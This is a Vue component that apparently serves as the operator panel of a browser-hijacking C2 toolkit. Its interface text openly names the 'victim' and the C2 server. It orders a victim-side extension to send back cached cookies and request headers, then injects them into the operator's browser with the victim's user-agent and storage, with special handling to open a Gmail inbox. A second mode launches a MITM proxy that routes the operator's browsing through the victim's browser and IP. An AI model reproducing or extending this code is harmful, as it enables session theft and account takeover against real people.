<template>
  <div v-if="agentId" class="cookie-takeover-panel">
    <el-tabs v-model="takeoverMode" class="takeover-tabs" type="border-card">
      <el-tab-pane label="扩展模式（Cookie 注入）" name="extension">
        <el-card shadow="never" class="inner-card">
      <template #header>
        <span>操作员扩展 · 注入 Cookie 并打开页面</span>
      </template>
      <el-alert type="info" :closable="false" show-icon style="margin-bottom: 12px">
        仅本模式需要<strong>操作员 Chrome 扩展</strong>（页面顶部可下载 ZIP）。接管时在<strong>新标签</strong>注入
        Cookie，并尽量复用受害者 Agent 侧请求头与 UA/语言（出站 IP/TLS 仍是你的电脑）。
        <div style="margin-top: 8px">
          需要<strong>完整浏览器会话、走受害者 Cookie 罐里的跨站请求</strong>时，请用右侧「MITM
          模式」：HTTPS 在你本机终结，由 Agent 在页内主世界代发 fetch。扩展注入模式无法替代系统级 MITM。
        </div>
      </el-alert>
      <el-form label-width="132px">
        <template v-if="!extIdConfigured || showExtIdEditor">
          <el-form-item label="扩展 ID">
            <div class="takeover-url-row">
              <el-input
                v-model="operatorExtIdInput"
                placeholder="chrome://extensions 里复制本扩展的 ID"
                clearable
                style="max-width: 400px"
              />
              <el-button type="primary" @click="saveOperatorExtId">保存</el-button>
              <el-button v-if="extIdConfigured && showExtIdEditor" @click="cancelExtIdEdit">取消</el-button>
            </div>
            <div class="form-hint" style="margin-top: 6px">
              首次：开发者模式 → 加载已解压（可用本页「下载操作员扩展 ZIP」解压后选择）→ 复制扩展 ID。
            </div>
          </el-form-item>
        </template>
        <el-form-item v-else label="操作员扩展">
          <el-tag type="success" effect="plain">已就绪</el-tag>
          <el-button link type="primary" style="margin-left: 8px" @click="showExtIdEditor = true">
            更改 ID
          </el-button>
        </el-form-item>
        <el-form-item label="缓存凭据">
          <div style="display: flex; align-items: center; gap: 8px; flex-wrap: wrap">
            <el-button
              type="primary"
              size="small"
              :loading="credentialsTaskLoading"
              @click="fetchCachedCredentials"
            >
              下发获取
            </el-button>
            <el-select
              v-model="selectedVaultCredentialKey"
              filterable
              placeholder="选已回传的凭据"
              style="flex: 1; min-width: 260px; max-width: 540px"
              :disabled="vaultCredentialRows.length === 0"
            >
              <el-option
                v-for="row in vaultCredentialRows"
                :key="row.key"
                :label="vaultCredentialOptionLabel(row)"
                :value="row.key"
              />
            </el-select>
            <el-button
              link
              type="primary"
              :icon="Refresh"
              @click="refreshVaultForCookie"
              :loading="vaultRefreshing"
            >
              刷新
            </el-button>
          </div>
          <div v-if="vaultCredentialRows.length === 0" class="form-hint" style="margin-top: 4px">
            先点「下发获取」拉取 Cookies + 请求头，等回传后点「刷新」选择。
          </div>
        </el-form-item>
        <el-form-item label="打开地址" required>
          <el-select
            v-model="takeoverTargetUrl"
            filterable
            allow-create
            default-first-option
            placeholder="选 Vault 后可从域名联想；不选 Vault 时请手输完整 URL"
            style="width: 100%; max-width: 640px"
          >
            <el-option
              v-for="u in suggestedUrlsForVault"
              :key="u"
              :label="u"
              :value="u"
            />
          </el-select>
        </el-form-item>
        <el-form-item>
          <el-button type="primary" :loading="vaultTakeoverLoading" @click="handleCookieTakeover">
            接管
          </el-button>
        </el-form-item>
      </el-form>
        </el-card>
      </el-tab-pane>

      <el-tab-pane label="MITM 模式" name="mitm">
        <el-card shadow="never" class="inner-card mitm-card">
      <template #header>
        <span>MITM 代理</span>
      </template>
      <el-alert type="info" :closable="false" show-icon style="margin-bottom: 12px">
        本模式通过 Agent 在目标浏览器内代发请求，流量从目标 IP 发出、使用目标 Cookie。
        操作员本机运行代理程序，将系统代理指向它即可浏览。
      </el-alert>

      <el-form label-width="110px">
        <el-form-item label="终端状态">
          <div style="display: flex; align-items: center; gap: 8px">
            <el-tag v-if="agentDetailLoading" type="info" effect="plain">同步中…</el-tag>
            <template v-else-if="agent">
              <el-tag :type="agent.is_online ? 'success' : 'danger'" effect="plain" size="small">
                {{ agent.is_online ? '在线' : '离线' }}
              </el-tag>
            </template>
            <el-tag v-else-if="agentDetailFailed" type="danger" effect="plain" size="small">未知</el-tag>
            <el-button :icon="Refresh" circle size="small" :loading="agentDetailLoading" @click="refreshAgentDetail" />
          </div>
        </el-form-item>

        <el-form-item>
          <template #label>
            <span>出网代理</span>
            <el-tooltip
              placement="top"
              effect="dark"
              content="CDN、字体等静态资源会由本机直接请求（不经 Agent），如果本机无法直连这些地址，可通过此代理出网。留空则直连。"
            >
              <el-icon style="margin-left: 4px; vertical-align: middle; cursor: help; color: #909399"><QuestionFilled /></el-icon>
            </el-tooltip>
          </template>
          <div style="display: flex; align-items: center; gap: 8px; flex-wrap: wrap">
            <el-select v-model="mitmProxyProto" style="width: 130px" size="default">
              <el-option label="HTTP" value="http" />
              <el-option label="SOCKS5" value="socks5" />
            </el-select>
            <el-input
              v-model="mitmProxyAddr"
              placeholder="127.0.0.1:7897（留空直连）"
              clearable
              style="min-width: 260px; max-width: 360px"
            />
          </div>
        </el-form-item>

        <el-form-item>
          <el-button
            type="primary"
            :loading="mitmCreating || agentDetailLoading"
            :disabled="mitmCreateDisabled"
            @click="createMitmSession"
          >
            创建会话
          </el-button>
          <span v-if="mitmCreateHint" class="form-hint" style="margin-left: 8px">{{ mitmCreateHint }}</span>
        </el-form-item>

        <template v-if="mitmSession">
          <el-form-item label="启动命令">
            <el-input :model-value="mitmProxyCmdWs" type="textarea" :rows="3" readonly style="max-width: 700px" />
            <div style="margin-top: 6px; display: flex; align-items: center; gap: 8px">
              <el-button type="primary" size="small" @click="copyMitmField('启动命令', mitmProxyCmdWs)">复制命令</el-button>
              <span class="form-hint">启动后按终端提示导入 <code>cert/cert.pem</code> 为受信任根证书，系统代理设为 <code>127.0.0.1:9080</code></span>
            </div>
          </el-form-item>
        </template>
      </el-form>
        </el-card>
      </el-tab-pane>
    </el-tabs>
  </div>
</template>

<script setup lang="ts">
import { ref, computed, onMounted, watch } from 'vue'
import { Refresh, QuestionFilled } from '@element-plus/icons-vue'
import { useAgentStore } from '../store/agentStore'
import { useTaskStore } from '../store/taskStore'
import { agentApi } from '../api/agent'
import { wsApiUrl } from '../api/config'
import {
  getStoredOperatorExtensionId,
  hasOperatorExtensionConfigured,
  sendReplayToOperatorExtension,
  setStoredOperatorExtensionId,
  type AgentReplayProfile,
} from '../utils/operatorExtension'
import type { AgentInfo, VaultEntry } from '../types'
import { ElMessage } from 'element-plus'

const props = defineProps<{ agentId: string }>()
const agentId = computed(() => (props.agentId || '').trim())

const agentStore = useAgentStore()
const taskStore = useTaskStore()
const agent = computed(() => agentStore.getAgentById(agentId.value))

/** 扩展 / MITM 分栏，避免混在一个长页里不知道点哪 */
const takeoverMode = ref<'extension' | 'mitm'>('extension')
const agentDetailLoading = ref(false)
const agentDetailFailed = ref(false)

const mitmCreateDisabled = computed(() => {
  if (!agentId.value) return true
  if (agentDetailLoading.value) return true
  if (agentDetailFailed.value) return true
  const a = agent.value
  if (!a) return true
  if (!a.is_online) return true
  return false
})

const mitmCreateHint = computed(() => {
  if (agentDetailLoading.value) return ''
  if (agentDetailFailed.value) return '请点击「重新同步」，或回到上一步点刷新列表后重选终端。'
  const a = agent.value
  if (!a) return '正在等待终端信息…'
  if (!a.is_online) return '服务端判定该终端离线；请确认受害者侧 Agent 扩展已打开并已连接 C2。'
  return ''
})

async function refreshAgentDetail() {
  if (!agentId.value) return
  agentDetailLoading.value = true
  agentDetailFailed.value = false
  try {
    const got = await agentStore.fetchAgentOne(agentId.value)
    agentDetailFailed.value = !got
  } catch {
    agentDetailFailed.value = true
  } finally {
    agentDetailLoading.value = false
  }
}

const mitmInTabContext = ref(true)
const mitmProxyProto = ref<'http' | 'socks5'>('http')
const mitmProxyAddr = ref('')
const mitmDirectProxy = computed(() => {
  const addr = mitmProxyAddr.value.trim()
  if (!addr) return ''
  return `${mitmProxyProto.value}://${addr}`
})
const mitmCreating = ref(false)
const mitmSession = ref<{
  session_id: string
  websocket_path: string
  note: string
  in_tab_context: boolean
} | null>(null)

const mitmWsUrl = computed(() => {
  const sid = mitmSession.value?.session_id
  if (!sid) return ''
  let token = ''
  try {
    token = localStorage.getItem('webstrike_access_token') || ''
  } catch {
    /* ignore */
  }
  return `${wsApiUrl(`/admin/operator-mitm/ws/${sid}`)}?token=${encodeURIComponent(token)}`
})

/** 默认附 -k：Python 校验控制台 wss 时常见自签证书失败（与浏览器信任的 MITM 根证书无关） */
const mitmProxyCmdWs = computed(() => {
  const u = mitmWsUrl.value
  if (!u) return ''
  const proxy = mitmDirectProxy.value.trim()
  const proxyArg = proxy ? ` --direct-proxy ${proxy}` : ''
  return `python3 -m operator_mitm_proxy --ws "${u}" -k${proxyArg}`
})

const vaults = computed(() => taskStore.vaults[agentId.value] || [])

interface VaultCredentialRow {
  key: string
  collected_at: number
  task_id: string
  cookieCount: number
  headerCount: number
  sourcePreview: string
  entry: VaultEntry
}

const operatorExtIdInput = ref('')
const takeoverTargetUrl = ref('')
const selectedVaultCredentialKey = ref('')
/** Vault 路径「接管」按钮独占 */
const vaultTakeoverLoading = ref(false)
const credentialsTaskLoading = ref(false)
async function fetchCachedCredentials() {
  if (!agentId.value) return
  credentialsTaskLoading.value = true
  try {
    const ok = await taskStore.createTask(agentId.value, 'get_cached_credentials', {})
    if (ok) {
      ElMessage.success('已下发获取凭据任务')
    } else {
      ElMessage.error('下发失败')
    }
  } finally {
    credentialsTaskLoading.value = false
  }
}

const vaultRefreshing = ref(false)
const extIdConfigured = computed(() => hasOperatorExtensionConfigured())
const showExtIdEditor = ref(!hasOperatorExtensionConfigured())

watch(extIdConfigured, (ok) => {
  if (!ok) showExtIdEditor.value = true
})

watch(
  agentId,
  async (id) => {
    mitmSession.value = null
    if (!id) return
    await refreshAgentDetail()
    void taskStore.fetchAgentVault(id)
  },
  { immediate: true },
)

async function copyMitmField(label: string, text: string) {
  if (!text) {
    ElMessage.warning('无可复制内容')
    return
  }
  try {
    await navigator.clipboard.writeText(text)
    ElMessage.success(`已复制${label}`)
  } catch {
    ElMessage.error('复制失败')
  }
}

async function createMitmSession() {
  if (!agentId.value) return
  mitmCreating.value = true
  try {
    await refreshAgentDetail()
    const fresh = agentStore.getAgentById(agentId.value)
    if (!fresh?.is_online) {
      ElMessage.warning('当前终端离线或未同步到最新状态，请确认受害者扩展在线后点「重新同步」再试')
      return
    }
    const r = await agentApi.createOperatorMitmSession({
      agent_id: agentId.value,
      in_tab_context: mitmInTabContext.value,
      ttl_sec: 3600,
    })
    mitmSession.value = {
      session_id: r.session_id,
      websocket_path: r.websocket_path,
      note: r.note,
      in_tab_context: r.in_tab_context,
    }
    ElMessage.success(
      '会话已创建：在本机启动 operator_mitm_proxy；断线后可用同一命令重连直至过期（JWT 过期需重新登录）'
    )
  } catch (e: unknown) {
    const msg =
      e && typeof e === 'object' && 'response' in e
        ? String((e as { response?: { data?: { detail?: string } } }).response?.data?.detail || '')
        : e instanceof Error
          ? e.message
          : String(e)
    ElMessage.error(msg || '创建失败')
  } finally {
    mitmCreating.value = false
  }
}

const saveOperatorExtId = () => {
  setStoredOperatorExtensionId(operatorExtIdInput.value)
  if (!hasOperatorExtensionConfigured()) {
    ElMessage.warning('请粘贴完整的扩展 ID')
    return
  }
  ElMessage.success('已保存')
  showExtIdEditor.value = false
}

const cancelExtIdEdit = () => {
  operatorExtIdInput.value =
    getStoredOperatorExtensionId() ||
    ((import.meta.env.VITE_OPERATOR_EXTENSION_ID as string) || '').trim()
  showExtIdEditor.value = false
}

function vaultEntryKey(v: VaultEntry): string {
  return (v.id && String(v.id)) || `${v.task_id}_${v.collected_at}`
}

/**
 * 从 Vault 条目的 data 中提取 Cookie 数组。
 * 兼容：旧版 { cookies: [] } 与 plan 回传 { v, chain: [{ c, d: { cookies } }] }。
 */
function extractVaultCookies(data: unknown): { domain?: string; name?: string; value?: string }[] | null {
  if (!data || typeof data !== 'object') return null
  const d = data as Record<string, unknown>
  const top = d.cookies
  if (Array.isArray(top) && top.length > 0) {
    return top as { domain?: string; name?: string; value?: string }[]
  }
  const chain = d.chain
  if (!Array.isArray(chain)) return null
  for (const step of chain) {
    if (!step || typeof step !== 'object') continue
    const st = step as Record<string, unknown>
    const inner = st.d
    if (inner && typeof inner === 'object') {
      const cookies = (inner as Record<string, unknown>).cookies
      if (Array.isArray(cookies) && cookies.length > 0) {
        return cookies as { domain?: string; name?: string; value?: string }[]
      }
    }
  }
  return null
}

function extractVaultRequestHeaders(data: unknown): Record<string, string> | null {
  if (!data || typeof data !== 'object') return null
  const d = data as Record<string, unknown>
  const pick = (v: unknown): Record<string, string> | null => {
    if (!v || typeof v !== 'object' || Array.isArray(v)) return null
    const out: Record<string, string> = {}
    for (const [k, val] of Object.entries(v as Record<string, unknown>)) {
      const kk = String(k || '').trim()
      if (!kk) continue
      out[kk] = String(val ?? '')
    }
    return Object.keys(out).length > 0 ? out : null
  }
  const top = pick(d.request_headers || d.headers || d.latest_headers)
  if (top) return top
  const chain = d.chain
  if (!Array.isArray(chain)) return null
  for (const step of chain) {
    if (!step || typeof step !== 'object') continue
    const inner = (step as Record<string, unknown>).d
    if (!inner || typeof inner !== 'object') continue
    const got = pick(
      (inner as Record<string, unknown>).request_headers ||
        (inner as Record<string, unknown>).headers ||
        (inner as Record<string, unknown>).latest_headers,
    )
    if (got) return got
  }
  return null
}

function summarizeCookieDomains(cookies: { domain?: string }[]): string {
  const all = new Set<string>()
  for (const c of cookies) {
    const d = (c.domain || '').replace(/^\./, '').trim()
    if (d) all.add(d)
  }
  const arr = [...all].slice(0, 5)
  return arr.join(', ') + (all.size > 5 ? ' …' : '')
}

function extractVaultHeaderHosts(data: unknown): string[] {
  const out = new Set<string>()
  const pushUrl = (u: unknown) => {
    const s = String(u || '').trim()
    if (!s) return
    try {
      const h = new URL(s).hostname.replace(/^\./, '').toLowerCase()
      if (h) out.add(h)
    } catch {
      // ignore
    }
  }
  const pushHost = (h: unknown) => {
    const s = String(h || '')
      .replace(/^\./, '')
      .trim()
      .toLowerCase()
    if (s) out.add(s)
  }
  const walk = (obj: unknown) => {
    if (!obj || typeof obj !== 'object') return
    const d = obj as Record<string, unknown>
    pushUrl(d.target_url)
    pushHost(d.target_host)
    if (d.latest && typeof d.latest === 'object') {
      const l = d.latest as Record<string, unknown>
      pushUrl(l.url)
      pushHost(l.host)
    }
    if (Array.isArray(d.items)) {
      for (const it of d.items) {
        if (!it || typeof it !== 'object') continue
        pushUrl((it as Record<string, unknown>).url)
      }
    }
    if (Array.isArray(d.chain)) {
      for (const st of d.chain) {
        if (!st || typeof st !== 'object') continue
        const inner = (st as Record<string, unknown>).d
        if (inner && typeof inner === 'object') walk(inner)
      }
    }
  }
  walk(data)
  return [...out]
}

const vaultCredentialRows = computed((): VaultCredentialRow[] => {
  const rows: VaultCredentialRow[] = []
  for (const v of vaults.value) {
    const cookies = extractVaultCookies(v.data)
    const headers = extractVaultRequestHeaders(v.data)
    const cookieCount = Array.isArray(cookies) ? cookies.length : 0
    const headerCount = headers ? Object.keys(headers).length : 0
    if (cookieCount === 0 && headerCount === 0) continue
    const hosts = extractVaultHeaderHosts(v.data)
    const cookiePreview = cookieCount > 0 ? summarizeCookieDomains(cookies as { domain?: string }[]) : ''
    const hostPreview = hosts.slice(0, 3).join(', ')
    const sourcePreview = [cookiePreview, hostPreview].filter(Boolean).join(' | ')
    rows.push({
      key: vaultEntryKey(v),
      collected_at: v.collected_at,
      task_id: v.task_id,
      cookieCount,
      headerCount,
      sourcePreview,
      entry: v,
    })
  }
  rows.sort((a, b) => b.collected_at - a.collected_at)
  return rows
})

function buildSuggestedUrls(row: VaultCredentialRow | null): string[] {
  if (!row) return []
  const set = new Set<string>()
  const cookies = extractVaultCookies(row.entry.data)
  if (cookies?.length) {
    for (const c of cookies) {
      const d = (c.domain || '').replace(/^\./, '').trim().toLowerCase()
      if (d) set.add(`https://${d}/`)
    }
  }
  const headerHosts = extractVaultHeaderHosts(row.entry.data)
  for (const h of headerHosts) set.add(`https://${h}/`)
  return [...set].sort()
}

const selectedVaultRow = computed(
  () => vaultCredentialRows.value.find((r) => r.key === selectedVaultCredentialKey.value) ?? null,
)

const suggestedUrlsForVault = computed(() => buildSuggestedUrls(selectedVaultRow.value))

function vaultCredentialOptionLabel(row: VaultCredentialRow): string {
  const t = new Date(row.collected_at * 1000).toLocaleString('zh-CN')
  return `${t} · Cookie ${row.cookieCount} · Header ${row.headerCount} · ${row.sourcePreview || '—'}`
}

watch(
  vaultCredentialRows,
  (rows) => {
    const k = selectedVaultCredentialKey.value
    if (k && !rows.some((r) => r.key === k)) {
      selectedVaultCredentialKey.value = ''
    }
    if (!selectedVaultCredentialKey.value && rows.length) {
      selectedVaultCredentialKey.value = rows[0].key
    }
  },
  { immediate: true },
)

watch(selectedVaultCredentialKey, (key) => {
  const row = vaultCredentialRows.value.find((r) => r.key === key) ?? null
  const urls = buildSuggestedUrls(row)
  takeoverTargetUrl.value = urls[0] || ''
})

function normalizeOpenUrl(raw: string): string | null {
  const t = raw.trim()
  if (!t) return null
  const withScheme = /^[a-zA-Z][a-zA-Z0-9+.-]*:\/\//.test(t) ? t : `https://${t}`
  try {
    const u = new URL(withScheme)
    // Gmail 常见误填 workspace 营销页，统一改到 mail 入口，避免误判为“接管失败”。
    if (u.hostname.toLowerCase() === 'workspace.google.com' && u.pathname.toLowerCase().includes('/gmail')) {
      return 'https://mail.google.com/mail/u/0/'
    }
    // 根路径多一次 302/鉴权跳转，易与扩展首包竞态叠加；直接进邮箱路径更稳。
    if (u.hostname.toLowerCase() === 'mail.google.com') {
      const p = (u.pathname || '/').replace(/\/+$/, '') || '/'
      if (p === '/' || p === '') {
        return 'https://mail.google.com/mail/u/0/'
      }
    }
    return u.toString()
  } catch {
    return withScheme
  }
}

function tryParseHostname(url: string): string | null {
  try {
    return new URL(url).hostname || null
  } catch {
    return null
  }
}

function filterCookiesForHost(
  cookies: Record<string, unknown>[],
  host: string,
): Record<string, unknown>[] {
  const hn = host.toLowerCase()
  return cookies.filter((c) => {
    const dom = String(c.domain || '')
      .replace(/^\./, '')
      .toLowerCase()
    if (!dom) return false
    return hn === dom || hn.endsWith(`.${dom}`)
  })
}

/** Vault 接管：用当前页已加载的 Agent 元数据对齐扩展请求头 */
function buildAgentProfileForReplay(a: AgentInfo | undefined): AgentReplayProfile | null {
  if (!a) return null
  const user_agent = (a.user_agent || '').trim()
  const language = (a.language || '').trim()
  if (!user_agent && !language) return null
  return {
    user_agent: user_agent || undefined,
    language: language || undefined,
    platform: (a.platform || '').trim() || undefined,
    timezone: (a.timezone || '').trim() || undefined,
    screen_resolution: (a.screen_resolution || '').trim() || undefined,
    browser: (a.browser || '').trim() || undefined,
    os: (a.os || '').trim() || undefined,
  }
}

function mergeAgentProfileWithBackend(
  localProfile: AgentReplayProfile | null,
  backendProfile: Record<string, unknown> | null | undefined,
): AgentReplayProfile | null {
  const out: AgentReplayProfile = { ...(localProfile || {}) }
  if (backendProfile && typeof backendProfile === 'object') {
    const pick = (k: string) => String((backendProfile as Record<string, unknown>)[k] || '').trim()
    const ua = pick('user_agent')
    const lang = pick('language')
    const plat = pick('platform')
    const tz = pick('timezone')
    const sr = pick('screen_resolution')
    const br = pick('browser')
    const os = pick('os')
    if (ua) out.user_agent = ua
    if (lang) out.language = lang
    if (plat) out.platform = plat
    if (tz) out.timezone = tz
    if (sr) out.screen_resolution = sr
    if (br) out.browser = br
    if (os) out.os = os
  }
  return Object.keys(out).length > 0 ? out : null
}

function mergeReplayHeadersWithProfile(
  headers: Record<string, string> | null | undefined,
  profile: AgentReplayProfile | null | undefined,
): Record<string, string> {
  const out: Record<string, string> = {}
  for (const [k, v] of Object.entries(headers || {})) {
    const kk = String(k || '').trim()
    if (!kk) continue
    out[kk] = String(v ?? '')
  }
  const findHeaderKey = (name: string): string | null => {
    const target = name.toLowerCase()
    for (const k of Object.keys(out)) {
      if (k.toLowerCase() === target) return k
    }
    return null
  }
  // 强制复用 Agent UA：若存在则覆盖同名头；不存在则补写 user-agent。
  const ua = String(profile?.user_agent || '').trim()
  if (ua) {
    const hit = findHeaderKey('user-agent')
    if (hit) out[hit] = ua
    else out['user-agent'] = ua
  }
  const lang = String(profile?.language || '').trim()
  if (lang) {
    const hit = findHeaderKey('accept-language')
    if (hit) out[hit] = lang
    else out['accept-language'] = lang
  }
  return out
}

const handleCookieTakeover = async () => {
  const row = selectedVaultRow.value
  const cookiesAll = row ? (extractVaultCookies(row.entry.data) as Record<string, unknown>[] | null) : null
  const headersAll = row ? extractVaultRequestHeaders(row.entry.data) || {} : {}
  const replayProfileLocal = buildAgentProfileForReplay(agent.value)
  let mergedHeaders = mergeReplayHeadersWithProfile(headersAll, replayProfileLocal)
  const openUrl = normalizeOpenUrl(takeoverTargetUrl.value)
  if (!openUrl) {
    ElMessage.warning('请选择或输入有效的打开地址')
    return
  }
  if (!hasOperatorExtensionConfigured()) {
    ElMessage.warning('请先在上方填写扩展 ID 并保存')
    return
  }
  const host = tryParseHostname(openUrl)
  let toInject = (cookiesAll || []) as Record<string, unknown>[]
  let storageSnapshot: { localStorage?: Record<string, string>; sessionStorage?: Record<string, string> } | null = null
  if (host && toInject.length > 0) {
    const matched = filterCookiesForHost(toInject, host)
    if (matched.length > 0) {
      toInject = matched
    }
  }

  // 统一优先走后端 replay-context（实时向 Agent 拉取；失败时再回退本地已选缓存）
  let replayProfile = replayProfileLocal
  try {
    const ctx = await agentApi.getReplayContext(agentId.value, { target_url: openUrl })
    if (Array.isArray(ctx.cookies) && ctx.cookies.length > 0) {
      toInject = ctx.cookies as Record<string, unknown>[]
    }
    if (ctx.request_headers && typeof ctx.request_headers === 'object') {
      mergedHeaders = mergeReplayHeadersWithProfile(ctx.request_headers, replayProfileLocal)
    }
    if (ctx.storage_snapshot && typeof ctx.storage_snapshot === 'object') {
      storageSnapshot = {
        localStorage:
          ctx.storage_snapshot.localStorage && typeof ctx.storage_snapshot.localStorage === 'object'
            ? (ctx.storage_snapshot.localStorage as Record<string, string>)
            : {},
        sessionStorage:
          ctx.storage_snapshot.sessionStorage && typeof ctx.storage_snapshot.sessionStorage === 'object'
            ? (ctx.storage_snapshot.sessionStorage as Record<string, string>)
            : {},
      }
    }
    replayProfile = mergeAgentProfileWithBackend(replayProfileLocal, ctx.agent_profile)
    if (Array.isArray(ctx.warnings) && ctx.warnings.length > 0) {
      ElMessage.info(ctx.warnings.slice(0, 2).join('；'))
    }
  } catch (e) {
    if ((!toInject || toInject.length === 0) && Object.keys(mergedHeaders).length === 0) {
      ElMessage.error('无法获取可复用的 Agent 凭据/请求头，请先执行“获取缓存凭据”或确认 Agent 在线')
      return
    }
    ElMessage.warning('实时拉取 Agent 凭据失败，已回退到当前选中的缓存凭据')
  }

  if ((!toInject || toInject.length === 0) && Object.keys(mergedHeaders).length === 0) {
    ElMessage.warning('当前目标无可复用的 Cookie 或请求头')
    return
  }

  vaultTakeoverLoading.value = true
  try {
    const r = await sendReplayToOperatorExtension({
      targetUrl: openUrl,
      cookies: toInject,
      requestHeaders: mergedHeaders,
      proxy: null,
      agentProfile: replayProfile,
      storageSnapshot,
      restoreProxyAfterMs: undefined,
    })
    if (r.cookieWarnings && Array.isArray(r.cookieWarnings) && r.cookieWarnings.length) {
      ElMessage.warning(`部分 Cookie 未写入: ${(r.cookieWarnings as string[]).slice(0, 3).join('; ')}`)
    }
    const applied = Number((r as Record<string, unknown>).appliedRequestHeadersCount || 0)
    if (Object.keys(mergedHeaders).length > 0 && applied <= 0) {
      ElMessage.warning('页面已打开，但请求头规则未生效（请重载操作员扩展后重试）')
    } else {
      ElMessage.success('已在新标签页打开')
    }
  } catch (e: unknown) {
    ElMessage.error(e instanceof Error ? e.message : String(e))
  } finally {
    vaultTakeoverLoading.value = false
  }
}

const refreshVaultForCookie = async () => {
  if (!agentId.value) return
  vaultRefreshing.value = true
  try {
    await taskStore.fetchAgentVault(agentId.value)
    if (vaultCredentialRows.value.length > 0) {
      ElMessage.success(`已刷新，找到 ${vaultCredentialRows.value.length} 条缓存凭据回传`)
    } else {
      ElMessage.info('已刷新，暂无缓存凭据回传数据')
    }
  } catch (error) {
    console.error('刷新 Vault 失败:', error)
    ElMessage.error('刷新失败')
  } finally {
    vaultRefreshing.value = false
  }
}


onMounted(() => {
  operatorExtIdInput.value =
    getStoredOperatorExtensionId() ||
    ((import.meta.env.VITE_OPERATOR_EXTENSION_ID as string) || '').trim()
})

</script>

<style scoped>
.form-hint {
  margin-left: 8px;
  color: #909399;
  font-size: 12px;
}
.takeover-hint {
  font-size: 13px;
  color: #606266;
  margin: 0 0 8px;
}
.takeover-url-row {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 8px;
}
.takeover-tabs {
  margin-top: 0;
}
.takeover-tabs :deep(.el-tabs__content) {
  padding: 12px 0 0;
}
.inner-card {
  border: none;
}
.inner-card.mitm-card {
  margin-top: 0;
}
.mitm-block {
  margin-bottom: 16px;
}
.mitm-step-title {
  font-weight: 600;
  color: #0f172a;
  margin: 20px 0 8px;
  font-size: 14px;
}
.mitm-step-title:first-of-type {
  margin-top: 0;
}
.mitm-step-desc {
  margin: 0 0 12px;
  font-size: 13px;
  line-height: 1.55;
  color: #475569;
}
.mitm-ca-list {
  margin: 0;
  padding-left: 1.25rem;
  line-height: 1.6;
}
.mitm-ca-list li {
  margin-bottom: 6px;
}
</style>
